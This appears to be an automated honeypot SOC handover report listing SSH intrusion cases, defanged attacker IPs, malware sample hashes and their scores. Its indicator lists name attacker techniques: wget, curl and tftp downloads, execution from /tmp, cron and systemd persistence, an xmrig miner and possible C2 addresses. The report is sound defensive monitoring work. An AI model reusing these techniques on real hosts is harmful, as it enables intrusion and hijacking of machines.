| `2026-12-24 00:40:57` | `cowrie.login.success` |
| `2026-12-24 00:40:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.222.204[.]123` to AbuseIPDB if not already reported
- [ ] Block `8.222.204[.]123` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d23a27a831d3

| Field | Detail |
|---|---|
| **Source IP** | `8.222.184[.]189` |
| **First Seen** | 2026-12-24 00:41 |
| **Last Seen** | 2026-12-24 00:41 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:41:40` | `cowrie.session.connect` |
| `2026-12-24 00:41:40` | `cowrie.client.version` |
| `2026-12-24 00:41:40` | `cowrie.client.kex` |
| `2026-12-24 00:41:41` | `cowrie.login.success` |
| `2026-12-24 00:41:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.222.184[.]189` to AbuseIPDB if not already reported
- [ ] Block `8.222.184[.]189` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a5e27b3ca0be

| Field | Detail |
|---|---|
| **Source IP** | `8.163.56[.]114` |
| **First Seen** | 2026-12-24 00:42 |
| **Last Seen** | 2026-12-24 00:42 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:42:09` | `cowrie.session.connect` |
| `2026-12-24 00:42:09` | `cowrie.client.version` |
| `2026-12-24 00:42:10` | `cowrie.client.kex` |
| `2026-12-24 00:42:11` | `cowrie.login.success` |
| `2026-12-24 00:42:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.163.56[.]114` to AbuseIPDB if not already reported
- [ ] Block `8.163.56[.]114` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0a1b7aedbc3f

| Field | Detail |
|---|---|
| **Source IP** | `139.59.90[.]37` |
| **First Seen** | 2026-12-24 00:42 |
| **Last Seen** | 2026-12-24 00:42 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:42:11` | `cowrie.session.connect` |
| `2026-12-24 00:42:11` | `cowrie.client.version` |
| `2026-12-24 00:42:11` | `cowrie.client.kex` |
| `2026-12-24 00:42:12` | `cowrie.login.success` |
| `2026-12-24 00:42:14` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `139.59.90[.]37` to AbuseIPDB if not already reported
- [ ] Block `139.59.90[.]37` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (59) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-0ff0bd00f16c | HIGH | `8.219.169[.]231` | 2026-12-24 00:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f203591f829c | HIGH | `47.237.17[.]229` | 2026-12-24 00:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1958730e8672 | HIGH | `35.130.192[.]180` | 2026-12-24 00:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-be512e39d897 | HIGH | `139.59.18[.]138` | 2026-12-24 00:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3724fd6c7031 | HIGH | `8.222.213[.]65` | 2026-12-24 00:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-de8e9f4ebd6d | HIGH | `47.236.29[.]31` | 2026-12-24 00:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-797a9660a014 | HIGH | `111.29.38[.]32` | 2026-12-24 00:57 | Y | 2 | 0 | `T1021.004 · T1078 · T1592` |
| IR-7e9ffcc77651 | HIGH | `114.35.59[.]237` | 2026-12-24 01:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-19859200ce69 | HIGH | `66.116.253[.]71` | 2026-12-24 01:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-26e08f49df8a | HIGH | `143.198.166[.]61` | 2026-12-24 01:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0dca2abdcb8d | HIGH | `85.69.240[.]210` | 2026-12-24 01:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-db5179e0f636 | HIGH | `115.29.228[.]46` | 2026-12-24 01:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-37cd4a07d534 | HIGH | `47.254.135[.]222` | 2026-12-24 01:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8e3c51d7ca14 | HIGH | `47.237.70[.]38` | 2026-12-24 01:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ebba925b9a6f | HIGH | `47.236.155[.]99` | 2026-12-24 01:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1c355310f135 | HIGH | `47.89.149[.]122` | 2026-12-24 01:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0f0b9a3eb319 | HIGH | `8.222.227[.]11` | 2026-12-24 01:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7b25b9aa038d | HIGH | `83.235.16[.]111` | 2026-12-24 01:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e426adcef33a | HIGH | `187.237.252[.]211` | 2026-12-24 01:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6db0e041da72 | HIGH | `169.128.70[.]60` | 2026-12-24 01:30 | Y | 4 | 0 | `T1078 · T1083` |
| IR-468458a27eeb | HIGH | `49.37.212[.]3` | 2026-12-24 01:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-47cef1e48b3a | HIGH | `92.118.39[.]63` | 2026-12-24 01:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4274273bd769 | HIGH | `47.76.150[.]11` | 2026-12-24 01:53 | Y | 0 | 0 | `T1078 · T1592` |
| IR-40d3b670bb9e | HIGH | `8.222.135[.]252` | 2026-12-24 02:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4c1dcd20aeaf | HIGH | `163.61.110[.]196` | 2026-12-24 02:16 | Y | 1 | 0 | `T1078 · T1592` |
| IR-4492be9d2ebe | HIGH | `47.90.178[.]193` | 2026-12-24 02:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1c7c36e71fe3 | HIGH | `129.121.141[.]205` | 2026-12-24 02:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-efc788b5408b | HIGH | `8.219.101[.]174` | 2026-12-24 02:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-427b772c40ee | HIGH | `43.167.4[.]127` | 2026-12-24 02:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e156b959dce2 | HIGH | `119.235.19[.]66` | 2026-12-24 02:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a86a981f8762 | HIGH | `35.206.163[.]251` | 2026-12-24 02:25 | Y | 2 | 0 | `T1078` |
| IR-ed7441c00eb8 | HIGH | `35.206.163[.]251` | 2026-12-24 02:25 | Y | 1 | 0 | `T1078` |
| IR-a91b7316f5fa | HIGH | `35.206.163[.]251` | 2026-12-24 02:25 | Y | 2 | 0 | `T1078` |
| IR-72e5ac4ef361 | HIGH | `35.206.163[.]251` | 2026-12-24 02:25 | Y | 0 | 0 | `T1078` |
| IR-7c936c61248f | HIGH | `35.206.163[.]251` | 2026-12-24 02:25 | Y | 13 | 0 | `T1078` |
| IR-adeff84531ef | HIGH | `47.236.72[.]72` | 2026-12-24 02:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-701602676a77 | HIGH | `103.132.243[.]250` | 2026-12-24 02:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4a87664206ee | HIGH | `98.70.48[.]241` | 2026-12-24 02:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-346201a14ca7 | HIGH | `50.6.205[.]13` | 2026-12-24 02:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c6a9e4619af8 | HIGH | `129.121.98[.]14` | 2026-12-24 02:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-77631c78f125 | HIGH | `45.194.92[.]27` | 2026-12-24 02:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5d48213707d3 | HIGH | `165.154.60[.]176` | 2026-12-24 02:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-26bc963741e1 | HIGH | `47.242.193[.]134` | 2026-12-24 02:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9643acdf42c8 | HIGH | `8.219.107[.]28` | 2026-12-24 02:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ae41610e8334 | HIGH | `47.237.69[.]225` | 2026-12-24 02:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7d1d8713680b | HIGH | `128.199.194[.]1` | 2026-12-24 02:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-882f537475b1 | HIGH | `77.90.185[.]29` | 2026-12-24 02:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b00d8044afd2 | HIGH | `35.210.250[.]71` | 2026-12-24 02:37 | Y | 2 | 0 | `T1078` |
| IR-ec1ae0dcdb79 | HIGH | `8.222.158[.]173` | 2026-12-24 02:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e57f3b1f1e85 | HIGH | `68.183.161[.]41` | 2026-12-24 02:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-251070eaa24c | HIGH | `47.237.132[.]133` | 2026-12-24 02:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-38a664322299 | HIGH | `181.94.237[.]129` | 2026-12-24 02:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-37d8188ce202 | HIGH | `118.196.119[.]108` | 2026-12-24 02:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bfd1a687c185 | HIGH | `47.237.26[.]61` | 2026-12-24 02:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-dc07c2b46c0d | HIGH | `161.35.204[.]228` | 2026-12-24 02:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-69d759485b65 | HIGH | `121.40.62[.]89` | 2026-12-24 02:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1d6f76877c3a | HIGH | `110.40.134[.]244` | 2026-12-24 02:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f267aa8bd8b9 | HIGH | `122.51.210[.]99` | 2026-12-24 02:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4ad55bcf43eb | HIGH | `47.237.14[.]43` | 2026-12-24 02:52 | Y | 0 | 0 | `T1078 · T1592` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **2** | 2026-12-24 01:19 | 2026-12-24 02:32 | 4m | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-24 00:01 | 2026-12-24 00:03 | 66s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-24 02:18 | 2026-12-24 02:20 | 120s | 0 | `T1592` | 🟢 LOW |
| `118.196.119[.]108` | 1 | 2026-12-24 02:42 | 2026-12-24 02:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `163.61.110[.]196` | 1 | 2026-12-24 02:15 | 2026-12-24 02:16 | 2s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `169.128.70[.]60` | 1 | 2026-12-24 01:30 | 2026-12-24 01:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]227` | 1 | 2026-12-24 02:32 | 2026-12-24 02:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `182.95.153[.]122` | 1 | 2026-12-24 00:33 | 2026-12-24 00:35 | 120s | 0 | `T1592` | 🟢 LOW |
| `20.9.36[.]57` | 1 | 2026-12-24 00:41 | 2026-12-24 00:41 | 1s | 0 | `T1592` | 🟢 LOW |
| `35.206.163[.]251` | 1 | 2026-12-24 02:25 | 2026-12-24 02:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.250[.]71` | 1 | 2026-12-24 02:36 | 2026-12-24 02:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.181[.]179` | 1 | 2026-12-24 01:08 | 2026-12-24 01:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.205.72[.]237` | 1 | 2026-12-24 02:09 | 2026-12-24 02:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]182` | 1 | 2026-12-24 00:56 | 2026-12-24 00:56 | 2s | 0 | `T1592` | 🟢 LOW |
| `65.49.20[.]68` | 1 | 2026-12-24 01:39 | 2026-12-24 01:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]21` | 1 | 2026-12-24 01:21 | 2026-12-24 01:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]63` | 1 | 2026-12-24 01:28 | 2026-12-24 01:28 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `169.128.70[.]60` | US | Fusiora Hosting | **100** ⚠️ | 5 |
| `35.130.192[.]180` | US | Charter Communications LLC | **100** ⚠️ | 50 |
| `187.237.252[.]211` | MX | Uninet S.A. de C.V. | **100** ⚠️ | 6 |
| `111.29.38[.]32` | CN | China Mobile Communications Corporation | **100** ⚠️ | 50 |
| `85.217.149[.]21` | CA | Modat B.V. | **100** ⚠️ | 50 |
| `85.69.240[.]210` | FR | Societe Francaise Du Radiotelephone - SFR SA | **100** ⚠️ | 50 |
| `182.95.153[.]122` | IN | Bharti Airtel Limited | **100** ⚠️ | 50 |
| `35.206.163[.]251` | BE | Google LLC | **100** ⚠️ | 50 |
| `8.222.213[.]65` | SG | Alibaba Cloud (Singapore) Private Limited | **100** ⚠️ | 0 |
| `39.109.61[.]174` | HK | TENGSHENG TECH LIMITED | **100** ⚠️ | 13 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1078](https://attack.mitre.org/techniques/T1078) | 87 |
| [T1592](https://attack.mitre.org/techniques/T1592) | 84 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 1 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 1 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004) | 1 |

---

## 🔕 False Positive Summary (16 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 11 |
| AbuseIPDB score 10 below threshold 25 | 1 |
| AbuseIPDB score 17 below threshold 25 | 1 |
| AbuseIPDB score 22 below threshold 25 | 1 |
| AbuseIPDB score 23 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 1 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 118 cases |
| Tool 34  | Credential Extractor        | ✅ 197 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 10 fingerprints |
| Tool 36  | Command Clustering          | ✅ 9 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 105 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 16 filtered (13.6%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 38 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 39 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 84 priority case(s) shown individually · 17 recon entry/entries in table (1 group(s) consolidating 2 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
